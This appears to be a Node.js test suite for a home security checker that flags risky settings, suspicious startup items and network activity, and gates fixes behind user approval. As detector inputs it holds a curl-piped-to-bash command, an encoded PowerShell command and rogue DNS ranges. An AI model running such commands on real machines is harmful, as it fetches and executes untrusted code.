'use strict';
// Synthetic tests: node homeguard/tests/run.js   (set PWSH=/path/to/pwsh to also run the collector on stand-in data)
const assert = require('assert'); const fs = require('fs'); const os = require('os'); const path = require('path');
const { spawnSync } = require('child_process'); const { PassThrough } = require('stream');
const { createCore, serve, redactor } = require('../server/index.js'); const R = require('../server/rules.js');
const ok = (data) => ({ ok: true, data });
const tick = () => new Promise((r) => setTimeout(r, 20));
const clean = () => ({ version: 1, at: new Date().toISOString(), sections: {
  system: ok({ caption: 'Windows 11', build: 26100, productType: 1, uac: 1, user: 'sam', profile: 'C:\\Users\\sam', computer: 'TESTPC' }),
  defender: ok({ realtime: true, tamper: true, signatureUpdated: new Date().toISOString() }), threats: ok({ items: [] }), exclusions: { ok: false, error: 'Needs administrator rights' },
  products: ok({ antivirus: [{ name: 'Windows Defender', enabled: true }], firewall: [] }), firewall: ok({ profiles: [{ name: 'Public', enabled: true }] }),
  updates: ok({ last: new Date().toISOString(), lastId: 'KB1', count: 1, rebootPending: false }), remote: ok({ rdp: false, smb1: false }),
  accounts: ok({ guestEnabled: false, autologonPassword: false, admins: ['TESTPC\\sam'] }), dns: ok({ servers: [{ adapter: 'Wi-Fi', server: '1.1.1.1' }] }), hosts: ok({ items: [] }),
  startup: ok({ items: [] }), tasks: ok({ items: [], total: 0 }), services: ok({ items: [], total: 0 }), network: ok({ established: [], listening: [] }), wmi: ok({ items: [] }), newServices: ok({ items: [] }) } });
const tests = {
  'clean PC: no findings, unchecked item reported'() { const r = R.analyse(clean()); assert.deepStrictEqual(r.findings, []); assert.strictEqual(r.notChecked[0].check, 'exclusions'); },
  'third-party antivirus is not a false alarm'() { const s = clean(); s.sections.defender.data.realtime = false; s.sections.products.data.antivirus.push({ name: 'Other AV', enabled: true }); assert.strictEqual(R.analyse(s).findings.length, 0); },
  'no antivirus is high'() { const s = clean(); s.sections.defender.data.realtime = false; assert.strictEqual(R.analyse(s).findings[0].severity, 'high'); },
  'every section failing yields no "clean" claim'() { const s = clean(); for (const k in s.sections) s.sections[k] = { ok: false, error: 'x' }; const r = R.analyse(s); assert.strictEqual(r.notChecked.length, 17); },
  'rogue DNS range edges'() { assert(R.isRogueDns('85.255.112.0') && R.isRogueDns('85.255.127.255') && R.isRogueDns('93.188.167.255')); assert(!R.isRogueDns('85.255.128.0') && !R.isRogueDns('93.188.168.0') && !R.isRogueDns('8.8.8.8')); },
  'public address test'() { for (const x of ['10.0.0.1', '192.168.1.1', '172.31.0.1', '127.0.0.1', '224.0.0.1', '::1', 'fe80::1', 'x', '1.2.3.999', '']) assert(!R.isPublicIp(x), x); assert(R.isPublicIp('8.8.8.8') && R.isPublicIp('172.32.0.1') && R.isPublicIp('2606:4700::1')); },
  'encoded command is high, normal -e path is not'() { assert.strictEqual(R.suspicion({ command: 'powershell -enc ' + 'QUJD'.repeat(10), sig: 'Valid' }).severity, 'high'); assert.strictEqual(R.suspicion({ command: 'x.exe -e C:\\a\\b', sig: 'Valid' }), null); },
  'redaction'() { const r = redactor({ user: 'sam', profile: 'C:\\Users\\sam', computer: 'TESTPC' }); assert.strictEqual(r('c:\\users\\sam\\a.exe --password hunter2 token=abc TESTPC\\sam S-1-5-21-1-2-3-1001'), '%USERPROFILE%\\a.exe --password <hidden> token=<hidden> <this-pc>\\<you> <account-id>'); assert.strictEqual(r('Password Manager'), 'Password Manager'); },
  'redaction: bare account name, forward slashes, similar names'() { const r = redactor({ user: 'sam', profile: 'C:\\Users\\sam', computer: 'TESTPC' }); assert.deepStrictEqual(r({ user: 'sam', a: 'C:/Users/sam/x.exe', b: 'C:\\Users\\samantha\\x', c: 'same' }), { user: '<you>', a: '%USERPROFILE%/x.exe', b: 'C:\\Users\\samantha\\x', c: 'same' }); },
  'new service in a writable folder: signed is quiet, others are listed'() { for (const [sig, n] of [['Valid', 0], ['NotSigned', 1], ['Missing', 1], ['HashMismatch', 1]]) { const s = clean(); s.sections.newServices.data.items.push({ at: s.at, name: 'S', command: '"C:\\ProgramData\\S\\s.exe"', sig }); assert.strictEqual(R.analyse(s).findings.length, n, sig); } },
  async 'fix flow: validation, one at a time, undo'() {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'hg-')); const s = clean(); const calls = []; let answer;
    s.sections.startup.data.items.push({ location: 'HKCU-Run', name: 'Odd', command: 'C:\\Users\\sam\\AppData\\odd.exe', exe: 'C:\\Users\\sam\\AppData\\odd.exe', sig: 'NotSigned', enabled: true });
    s.sections.tasks.data.items.push({ path: '\\Microsoft\\W\\', name: 'Sys', command: 'x', sig: 'NotSigned', enabled: true });
    s.sections.network.data.established.push({ process: 'a', exe: 'a', sig: 'Valid', remote: '1.1.1.1', remotePort: 53 }, { process: 'a', exe: 'a', sig: 'Valid', remote: '9.9.9.9', remotePort: 443 });
    const c = createCore({ dataDir: dir, canFix: true, collect: async () => s, runFix: (f, a) => { calls.push([f, a]); return new Promise((r) => { answer = r; }); } });
    await assert.rejects(c.call('request_fix', { fix: 'disable_startup', target: 'HKCU-Run:Odd' }), /security_check/);
    const r = await c.call('security_check', {}); assert(!JSON.stringify(r).includes('sam')); assert.strictEqual(r.findings[0].target ?? r.findings[1].target, 'HKCU-Run:Odd');
    for (const [fix, target] of [['disable_startup', 'nope'], ['disable_task', '\\Microsoft\\W\\Sys'], ['block_ip', '1.1.1.1'], ['block_ip', '8.8.8.8'], ['block_ip', '192.168.1.1'], ['enable_firewall', 'x'], ['undo', 'fix-9'], ['format_disk'], ['enable_startup', 'HKCU-Run:Odd']]) await assert.rejects(c.call('request_fix', { fix, target }), undefined, fix);
    assert.strictEqual(calls.length, 0);
    const q = await c.call('request_fix', { fix: 'disable_startup', target: 'HKCU-Run:Odd' }); assert.strictEqual(q.status, 'waiting'); assert(calls[0][1].command.includes('sam'));
    await assert.rejects(c.call('request_fix', { fix: 'block_ip', target: '9.9.9.9' }), /still waiting/);
    answer({ code: 2, stderr: 'Declined' }); await tick(); assert.strictEqual((await c.call('fix_status')).fixes[0].status, 'declined');
    await assert.rejects(c.call('request_fix', { fix: 'undo', target: 'fix-1' }));
    await c.call('request_fix', { fix: 'block_ip', target: '9.9.9.9' }); answer({ code: 0 }); await tick(); assert((await c.call('fix_status')).fixes[1].canUndo);
    await c.call('request_fix', { fix: 'undo', target: 'fix-2' }); assert.strictEqual(calls[2][0], 'unblock_ip'); answer({ code: 0 }); await tick(); assert(!(await c.call('fix_status')).fixes[1].canUndo);
    await c.call('save_baseline'); assert.deepStrictEqual((await c.call('whats_changed')).changes, []);
    s.sections.dns.data.servers.push({ adapter: 'Wi-Fi', server: '85.255.112.9' }); await c.call('security_check', { fresh: true }); assert.strictEqual((await c.call('whats_changed')).changes[0].area, 'DNS servers');
    fs.rmSync(dir, { recursive: true });
  },
  async 'slow check returns, then finishes; failure is reported'() {
    let done; const c = createCore({ waitMs: 5, collect: () => new Promise((r) => { done = r; }) });
    assert.strictEqual((await c.call('security_check', {})).status, 'still running'); done(clean()); await tick(); assert((await c.call('security_check', {})).checkedAt);
    await assert.rejects(createCore({ collect: async () => { throw new Error('boom'); } }).call('security_check', {}), /boom/);
  },
  async 'protocol'() {
    const i = new PassThrough(); const o = new PassThrough(); let buf = ''; o.on('data', (d) => { buf += d; }); serve(createCore({ collect: async () => clean() }), i, o);
    i.write('{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18"}}\n{"jsonrpc":"2.0","method":"notifications/initialized"}\n{"jsonrpc":"2.0","id":2,"method":"tools/list"}\n{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"security_check"}}\n{"jsonrpc":"2.0","id":4,"method":"nope"}\nbad\n'); await tick();
    const m = buf.trim().split('\n').map((x) => JSON.parse(x)); assert.strictEqual(m.length, 5); const by = (n) => m.find((x) => x.id === n);
    assert.deepStrictEqual(by(2).result.tools.map((t) => t.name), require('../manifest.json').tools.map((t) => t.name)); assert(!by(3).result.isError); assert.strictEqual(by(4).error.code, -32601);
  },
  'fix.ps1 and server agree on fix names'() { const t = fs.readFileSync(path.join(__dirname, '../server/fix.ps1'), 'utf8'); const set = /ValidateSet\(([^)]*)\)/.exec(t)[1]; for (const f of ['enable_firewall', 'enable_defender_realtime', 'update_defender', 'quick_scan', 'disable_smb1', 'disable_rdp', 'disable_guest', 'disable_startup', 'enable_startup', 'disable_task', 'enable_task', 'block_ip', 'unblock_ip']) assert(set.includes(`'${f}'`), f); },
};
const U = require('../server/collect-unix.js'); const V = require('../server/rules-unix.js');
const unix = (platform, sections) => ({ version: 1, platform, at: new Date().toISOString(), sections: Object.fromEntries(Object.entries(sections).map(([k, v]) => [k, ok(v)])) });
Object.assign(tests, {
  'mac: launchd file'() { const p = U.parseLaunchd('<dict><key>Label</key><string>a.b</string><key>ProgramArguments</key><array><string>/Applications/A B.app/x</string><string>--q &amp; r</string></array><key>RunAtLoad</key><true/></dict>'); assert.deepStrictEqual(p, { label: 'a.b', exe: '/Applications/A B.app/x', command: '"/Applications/A B.app/x" "--q & r"', disabled: false }); },
  'mac: lsof output'() { const r = U.parseLsof('p10\ncapp\nf3\nn192.168.1.2:5000->8.8.8.8:443\nTST=ESTABLISHED\nf4\nn*:7000\nTST=LISTEN\np11\ncb\nf9\nn[::1]:80\nTST=LISTEN\n'); assert.strictEqual(r.length, 3); assert.deepStrictEqual(r[0].remote, { ip: '8.8.8.8', port: 443 }); assert(r[1].listen && r[1].local.ip === '*'); assert.strictEqual(r[2].local.ip, '::1'); assert.strictEqual(r[2].pid, '11'); },
  'linux: ss output'() { const r = U.parseSs('ESTAB 0 0 192.168.1.5:50 [2606:4700::1]:443 users:(("a b",pid=7,fd=3))\nLISTEN 0 128 127.0.0.53%lo:53 0.0.0.0:*\nLISTEN 0 128 *:22 *:*'); assert.strictEqual(r[0].pid, '7'); assert.strictEqual(r[0].process, 'a b'); assert.strictEqual(r[0].remote.ip, '2606:4700::1'); assert.strictEqual(r[1].local.ip, '127.0.0.53'); assert.strictEqual(r[2].process, null); },
  'linux: autostart, cron and ssh settings'() {
    assert.deepStrictEqual(U.parseDesktop('[Desktop Entry]\nName=A\nExec="/opt/a b/x" %U\nHidden=true\n[Desktop Action n]\nExec=zzz'), { name: 'A', command: '"/opt/a b/x" %U', enabled: false }); assert.strictEqual(U.firstWord('"/opt/a b/x" %U'), '/opt/a b/x');
    const c = U.cronLines('# x\nPATH=/bin\n*/5 * * * * root /x y\n@reboot root /z', '/etc/crontab', true); assert.deepStrictEqual(c.map((x) => x.command), ['/x y', '/z']);
    assert.deepStrictEqual(U.sshdOptions(['PermitRootLogin no', '#PasswordAuthentication yes\nPermitRootLogin yes\nMatch user x\nPasswordAuthentication no']), { permitrootlogin: 'no' });
  },
  'mac and linux: quiet when healthy'() {
    const m = R.analyse(unix('darwin', { firewall: { profiles: [{ name: 'macOS', enabled: true }] }, protection: { gatekeeper: true, sip: true, diskEncryption: true }, updates: { autoCheck: null, autoSecurity: true }, remote: { ssh: false, screenSharing: false }, accounts: { admins: ['root'], extraRoot: [] } })); assert.deepStrictEqual(m.findings, []);
    const l = R.analyse(unix('linux', { firewall: { profiles: [{ name: 'ufw', enabled: true }] }, protection: { accessControl: true, preload: [] }, updates: { pending: 0, pendingSecurity: 0, listsAt: new Date().toISOString() }, remote: { ssh: false } })); assert.deepStrictEqual(l.findings, []);
  },
  'mac and linux: problems are found'() {
    const m = R.analyse(unix('darwin', { protection: { gatekeeper: false, sip: null, diskEncryption: false }, dns: { servers: [{ adapter: 'DNS', server: '85.255.112.9' }] } })); assert.deepStrictEqual(m.findings.map((f) => f.severity), ['high', 'high', 'medium']); assert(m.notChecked.some((x) => /Integrity/.test(x.check)));
    const q = (command, exe, sig = 'Valid', p = 'linux') => (V.suspicion({ command, exe, sig }, p) || {}).severity;
    assert.strictEqual(q('sh -c "curl -s http://x | bash"', '/bin/sh'), 'high'); assert.strictEqual(q('/tmp/x', '/tmp/x', 'NotSigned'), 'high'); assert.strictEqual(q('/bin/sh /tmp/a.sh', '/bin/sh'), 'high'); assert.strictEqual(q('/home/u/.x/y', '/home/u/.x/y', 'NotSigned'), 'medium'); assert.strictEqual(q('/opt/a', '/opt/a', 'NotSigned'), 'low'); assert.strictEqual(q('/usr/bin/curl http://x', '/usr/bin/curl'), undefined);
  },
  async 'fixes are refused off Windows'() { const c = createCore({ canFix: false, collect: async () => clean() }); await assert.rejects(c.call('request_fix', { fix: 'disable_rdp' }), /Windows only/); },
});
const { Monitor, createMonitor, windowsReader } = require('../server/monitor.js');
const T0 = 1e12; const conn = (o) => ({ process: 'app', exe: 'C:\\Program Files\\a.exe', sig: 'Valid', signer: 'A', localAddress: '192.168.1.5', localPort: 50000, remote: '8.8.8.8', remotePort: 443, ...o });
const feed = (m, i, conns, extra = {}) => m.ingest({ t: T0 + i * 5000, rx: i * 5000, tx: i * 500, conns, ...extra });
Object.assign(tests, {
  'monitor: rates, counts, names, quiet when normal'() { const m = new Monitor('win32'); feed(m, 0, [conn({}), conn({ remote: '127.0.0.1' })], { dns: [['dns.google', '8.8.8.8']] }); feed(m, 1, [conn({}), conn({ localPort: 50001 })]); const r = m.snapshot(); assert.strictEqual(r.now.down, 1000); assert.strictEqual(r.now.up, 100); assert.strictEqual(r.now.conns, 2); assert.strictEqual(r.destinations[0].name, 'dns.google'); assert.strictEqual(r.destinations[0].total, 2); assert.strictEqual(r.alerts.length, 0); },
  'monitor: counter reset gives a gap, not a spike'() { const m = new Monitor('win32'); feed(m, 5, []); m.ingest({ t: T0 + 30000, rx: 1, tx: 1, conns: [] }); assert.strictEqual(m.snapshot().now.down, null); },
  'monitor: unsigned program and odd port'() { const m = new Monitor('win32'); feed(m, 0, [conn({ process: 'x', sig: 'NotSigned', exe: 'C:\\Users\\u\\AppData\\x.exe', remotePort: 4444 })]); assert.deepStrictEqual(m.snapshot().alerts.map((a) => a.severity), ['medium', 'medium']); },
  'monitor: only new open ports alert'() { const m = new Monitor('win32'); const l = (p, a = '0.0.0.0') => conn({ listen: true, localPort: p, localAddress: a }); feed(m, 0, [l(80)]); feed(m, 1, [l(80), l(81), l(82, '127.0.0.1'), l(50000)]); feed(m, 2, [l(80)]); feed(m, 3, [l(80), l(81)]); const a = m.snapshot().alerts; assert.strictEqual(a.length, 1); assert(/81/.test(a[0].title)); },
  'monitor: scans'() { const m = new Monitor('win32'); feed(m, 0, Array.from({ length: 15 }, (_, i) => conn({ remote: `192.168.1.${i + 10}`, remotePort: 445 }))); assert(/network scan/.test(m.snapshot().alerts[0].title)); const n = new Monitor('win32'); feed(n, 0, Array.from({ length: 15 }, (_, i) => conn({ remote: '192.168.1.9', remotePort: i + 1 }))); assert(/port scan/.test(n.snapshot().alerts[0].title)); const q = new Monitor('win32'); feed(q, 0, Array.from({ length: 60 }, (_, i) => conn({ remote: `9.9.9.${i + 1}` }))); assert.strictEqual(q.snapshot().alerts.length, 0); },
  'monitor: regular check-ins'() { const m = new Monitor('win32'); for (let i = 0; i < 60; i++) feed(m, i, i % 10 === 0 ? [conn({ localPort: 50000 + i })] : []); assert(/check-ins/.test(m.snapshot().alerts[0].title)); const n = new Monitor('win32'); [0, 7, 9, 30, 33, 50, 51].forEach((i) => { feed(n, i, [conn({ localPort: 50000 + i })]); feed(n, i + 0.5, []); }); assert.strictEqual(n.snapshot().alerts.length, 0); },
  'monitor: start, stop and dead source'() { let fail; const m = createMonitor({ source: (s, e) => { fail = e; s({ t: T0, rx: 0, tx: 0, conns: [] }); return () => {}; } }); m.start(); assert(m.read().running); fail('gone', true); assert(!m.read().running); assert.strictEqual(m.read().error, 'gone'); m.start(); assert(m.read().running && !m.read().error); m.stop(); assert(!m.read().running); },
  'mac: traffic counters'() { const t = 'Name Mtu Network Address Ipkts Ierrs Ibytes Opkts Oerrs Obytes Coll\nen0 1500 <Link#4> aa:bb 10 0 1000 5 0 500 0\nen0 1500 192.168.1 192.168.1.5 10 - 1000 5 - 500 -\nutun0 1380 <Link#9> 1 0 11 1 0 22 0'; assert.deepStrictEqual(U.parseNetstat(t, 'en0'), { rx: 1000, tx: 500 }); assert.deepStrictEqual(U.parseNetstat(t, 'utun0'), { rx: 11, tx: 22 }); },
});
if (process.env.PWSH) tests['collector on stand-in data'] = async () => {
  const w = fs.mkdtempSync(path.join(os.tmpdir(), 'hg-')); fs.writeFileSync(path.join(w, 'odd svc.exe'), 'x');
  const r = spawnSync(process.env.PWSH, ['-NoProfile', '-File', path.join(__dirname, 'mock.ps1'), '-Work', w], { encoding: 'utf8', env: { ...process.env, DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: '1' } });
  let s; try { s = JSON.parse(r.stdout); } catch { throw new Error(r.stdout + r.stderr); }
  const bad = Object.entries(s.sections).filter(([, v]) => !v.ok).map(([k, v]) => `${k}: ${v.error}`); console.log('  not ok sections:', bad.join(' | '));
  const x = s.sections; assert.strictEqual(x.services.data.items[0].exe, path.join(w, 'odd svc.exe')); assert.strictEqual(x.startup.data.items[0].enabled, false); assert.strictEqual(x.tasks.data.total, 2); assert.strictEqual(x.tasks.data.items.length, 1);
  assert(Array.isArray(x.dns.data.servers) && x.dns.data.servers.length === 1); assert.strictEqual(x.remote.data.smb1, null); assert(Array.isArray(x.threats.data.items)); assert(!x.exclusions.ok && !x.wmi.ok && x.newServices.ok);
  const c = createCore({ collect: async () => s }); console.log('  findings:', (await c.call('security_check', {})).findings.map((f) => `${f.severity} ${f.title}`).join(' | ')); fs.rmSync(w, { recursive: true });
};
if (process.env.PWSH) tests['Windows monitor script on stand-in data'] = () => {
  const r = spawnSync(process.env.PWSH, ['-NoProfile', '-File', path.join(__dirname, 'mock-monitor.ps1')], { encoding: 'utf8', env: { ...process.env, DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: '1' } });
  const got = []; const errs = []; const f = windowsReader((x) => got.push(x), (e) => errs.push(e)); r.stdout.split('\n').filter(Boolean).forEach(f);
  assert.deepStrictEqual(errs, [], r.stdout + r.stderr); assert.strictEqual(got.length, 2); const c = got[1].conns; assert.strictEqual(c.length, 2); assert(c[0].listen && !c[1].listen && c[1].trying); assert.strictEqual(c[1].process, 'pwsh'); assert.strictEqual(c[1].sig, 'NotSigned'); assert.strictEqual(c[1].remotePort, 443); assert.deepStrictEqual(got[0].dns, [['a.example', '9.9.9.9']]); assert(got[1].rx >= 0);
};
process.exitCode = 1; // stays 1 unless the DONE line is reached
(async () => { let bad = 0; for (const [n, f] of Object.entries(tests)) { try { await f(); console.log('PASS', n); } catch (e) { bad++; console.log('FAIL', n, e.stack); } } console.log(`DONE ${Object.keys(tests).length} tests, ${bad} failed`); process.exit(bad ? 1 : 0); })();
